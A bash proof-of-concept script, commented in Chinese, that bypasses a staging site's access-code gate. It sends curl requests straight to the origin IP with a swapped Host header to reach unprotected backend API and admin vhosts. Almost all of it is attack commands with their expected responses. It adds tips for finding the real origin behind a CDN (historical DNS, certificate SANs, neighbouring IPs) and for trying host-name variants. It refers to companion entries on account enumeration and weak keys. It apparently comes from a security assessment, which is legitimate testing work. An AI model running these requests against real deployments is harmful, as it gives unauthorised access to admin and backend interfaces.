#!/usr/bin/env bash
# site-gate（访问码门禁）覆盖缺口：门禁只挂"玩家站 vhost"，同一源站 IP 换 Host 头
# 即落入未受保护的 api-*/admin vhost。适用于 staging/dev 多 vhost 共用一台源站的部署。
# 占位符：ORIGIN=源站IP；GATE_HOST=受门禁玩家站域；API_HOST=后台 API 域；ADMIN_HOST=admin 前端域。

ORIGIN=52.20.90.41
GATE_HOST=staging.example.com
API_HOST=api-staging.example.com
ADMIN_HOST=admin-staging.example.com

# ① 阴性对照：玩家站 vhost 上门禁确实生效
curl -sk --noproxy '*' -H "Host: $GATE_HOST" "https://$ORIGIN/api/site-gate"
# → HTTP 401，body 含 Incorrect code.  ⇒ 门禁存在

# ② 换 Host：门禁完全不生效，NestJS 后台 API 匿名可达
curl -sk --noproxy '*' -H "Host: $API_HOST" "https://$ORIGIN/api/v1/health"
# → HTTP 200 {"status":"ok"} + X-Powered-By: Express  ⇒ 后台 API 无门禁

# ③ 任意未匹配 Host 落默认 vhost，admin 管理前端同样无门禁
curl -sk --noproxy '*' -H "Host: $ADMIN_HOST" "https://$ORIGIN/login"
# → HTTP 200 管理后台登录页 SPA（实测约 17KB）

# ④ 无需访问码直达后台认证接口（本步只验证可达性；账号枚举/弱密钥见配套条目）
curl -sk --noproxy '*' -H "Host: $API_HOST" -H 'Content-Type: application/json' \
  -d '{"email":"admin@example.com","password":"wrongpass"}' \
  "https://$ORIGIN/api/v1/admin/auth/login"
# → HTTP 401 {"message":"Invalid credentials",...}  ⇒ 接口可无码直达

# 判据：玩家站 Host 打 /api/site-gate 出 401/302 门禁页，同 IP 换 api-*/admin-* Host
# 打后台路径返回业务响应（200 health / 登录页）⇒ 门禁绕过成立。
#
# 失败常见原因：
# - 打到 CDN/网关而非源站：按 Host 正常路由或统一拦截 ⇒ 先定位真源站
#   （历史 DNS、证书 SAN 反查、旁站 IP），--noproxy 直连后重试（走代理会回 CDN 边缘）。
# - 后台 vhost 也有独立门禁：换 Host 仍出门禁页 ⇒ 该环境门禁挂在外层，此路线不通。
# - 直连源站 + 未匹配 Host 部分网关回 400/421 ⇒ 多试 Host 变体
#   （api-dev. / api-staging. / admin-*. 前缀组合）。